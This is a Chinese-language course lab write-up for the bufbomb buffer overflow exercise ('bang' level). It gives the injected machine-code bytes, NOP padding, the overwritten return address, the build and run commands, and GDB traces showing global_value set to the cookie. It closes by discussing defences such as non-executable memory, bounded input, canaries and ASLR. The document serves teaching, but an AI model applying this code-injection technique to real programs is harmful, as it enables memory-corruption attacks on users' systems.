# bang（扩展）：全局状态为什么影响下一次调用？

[实验五](../实验五.pdf)的扩展题 bang 对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)的 Level 2。原题的 `bang` 不比较自己的整数参数，而是比较全局变量 `global_value` 与 cookie；任务是把 `global_value` 改成 cookie，再进入 `bang`。下面的地址、寄存器和运行结果来自 2026-12-26 的 SSH 复核，userid 为仓库默认的 `20241003223`，cookie 为 `0x6a64d17e`。命令都在 `labs/lab05` 目录运行。

## 1. 先看 `bang` 比较的是哪两个地址

```sh
objdump -M att --no-show-raw-insn --disassemble=bang materials/bufbomb
```

```asm
08049453 <bang>:
 8049459: mov    0x804d1a8,%eax
 804945e: mov    %eax,%edx
 8049460: mov    0x804d1a0,%eax
 8049465: cmp    %eax,%edx
 8049467: jne    804948e <bang+0x3b>
 ...
 8049482: push   $0x2
 8049484: call   8049dbb <validate>
 ...
 80494a9: call   8049130 <exit@plt>
```

`0x804d1a8` 是 `global_value`，`0x804d1a0` 是 cookie；GDB 的 `x/wx 0x804d1a8` 会把它标成 `<global_value>`。相等时程序打印 `0x804b0a0` 处的 `"Bang!: You set global_value to 0x%x\n"` 并调用 `validate(2)`，否则打印 `0x804b0c5` 处的 `"Misfire: global_value = 0x%x\n"`。整段 `bang` 没有访问 `0x8(%ebp)`（也就是 `val`），所以把参数改成 cookie 并不能通过；要改的是 `0x804d1a8` 这个四字节。

`global_value` 不和一次函数调用绑定，同一进程里下一次调用还会读到上次留下的值；重新运行 `bufbomb` 是新进程，又从初始值 0 开始。本题只进入 `bang` 一次，所以要在它之前把值写好。

## 2. 在 `getbuf` 的缓冲区里放一段写内存的代码

先看 `getbuf` 的缓冲区起点和返回地址距离：`$ebp-0x67` 到 `$ebp` 是 103 字节，再到 `$ebp+4` 共 107 字节。这次不把返回地址写成已有函数，而写缓冲区首地址 `0x55683359`，让那里的字节作为指令执行。

[make_payload.py](make_payload.py) 从偏移 0 开始放的是：

```text
c7 05 a8 d1 04 08 7e d1 64 6a     movl $0x6a64d17e,0x804d1a8
68 53 94 04 08                     push $0x08049453
c3                                 ret
```

第一条指令的 `c7 05` 是 `movl 立即数,绝对地址` 的机器码，随后是目标地址和 cookie 的小端字节 `7e d1 64 6a`。`push` 把 `bang` 的入口压栈，`ret` 把它弹出到 `%eip`，程序就进入 `bang`。机器码之后到偏移 106 的空位填 `0x90`（NOP），偏移 107–110 写返回地址的小端 `59 33 68 55`。

`getbuf` 的 `leave` 会把被覆盖的旧 `%ebp` 弹出（这里的填充是 NOP，所以 `%ebp` 成为 `0x90909090`），但 `bang` 的序言随即用当前 `%esp` 建立自己的帧，而且它最后 `exit(0)`，不会再返回到这个损坏的帧里，所以旧的 `%ebp` 不需要恢复。

## 3. 运行 `bufbomb`：看 `global_value` 是否等于 cookie

```sh
cd labs/lab05
make -B build/t03-bang.hex
materials/hex2raw < build/t03-bang.hex > /tmp/lab05-bang.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-bang.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Bang!: You set global_value to 0x6a64d17e
VALID
NICE JOB!
exit=0
```

打印出的 `global_value` 等于 cookie，并且出现 `VALID` 和 `NICE JOB!`，才说明走了验证分支。进程退出状态为 0 不能单独当证据：失败分支同样调用 `exit(0)`。

## 4. 在 GDB 里看 `global_value` 从 0 变成 cookie

```gdb
set pagination off
break *0x8049c50
break *0x8049453
run -u 20241003223 < /tmp/lab05-bang.raw
x/wx $ebp+4
x/wx 0x804d1a8
continue
x/wx 0x804d1a8
p/x *(unsigned int*)0x804d1a0
continue
```

关键输出：

```text
Breakpoint 1, 0x08049c50 in getbuf ()
0x556833c4 <_reserved+1033156>:	0x55683359
0x804d1a8 <global_value>:	0x00000000
Breakpoint 2, 0x08049453 in bang ()
0x804d1a8 <global_value>:	0x6a64d17e
$1 = 0x6a64d17e
```

第一处停在 `Gets` 返回之后，`$ebp+4` 的返回地址已经是缓冲区首地址 `0x55683359`，而 `global_value` 还是 0。继续执行到 `bang` 的第一条指令，`global_value` 已经变成 `0x6a64d17e`，与 `0x804d1a0` 处的 cookie 相同；后面的 `cmp` 因此走相等分支。这个 `0x55683359` 属于这次默认 userid 的构建，换构建或换 userid 时要重新核对。

## 5. 跳到缓冲区后，为什么能执行那串字节

用 GDB 在 `launcher` 调用 `mmap` 之后停一下，就能看到存放缓冲区的映射权限：

```gdb
break *0x8049947
run -u 20241003223 < /dev/null
info proc mappings
```

其中与缓冲区有关的一行是：

```text
0x55587000 0x55687000   0x100000  0x0  rwxp
```

`bufbomb` 的 `launcher` 调用 `mmap(0x55587000, 0x100000, 7, 0x132, 0, 0)`，`prot = 7` 包含可读、可写和可执行，随后它把栈指针切到这块区域。所以返回地址指向缓冲区后，写入的机器码能被取指执行。这里 `readelf -W -l materials/bufbomb | grep GNU_STACK` 显示的 `GNU_STACK` 仍是 `RW`；那说的是内核分配的普通栈，不是这块 `rwxp` 映射。

## 6. 只让栈不可执行，就能挡住这一关吗？

把 `mmap` 的 `PROT_EXEC` 去掉，`ret` 到缓冲区的第一字节就会失败，这一关的机器码路线会被挡住。但 smoke、fizz 不需要执行栈上的新指令：它们只把返回地址改成已有的 `smoke` 或 `fizz`，那条路线不会因此失效。

更根本的修复仍是不让 `getbuf` 的写入越过缓冲区：把 `Gets` 换成有长度参数的输入函数并检查返回值或截断情况；栈金丝雀能在函数返回前发现返回地址和保存的 `%ebp` 被改写；PIE 和 ASLR 让写死的绝对地址变得不可靠。它们挡住的是不同环节，不能相互替代。

[源码](make_payload.py) · [配套说明](../details/t03-bang.md) · [上题](../t02-fizz/README.md) · [实验目录](../README.md)
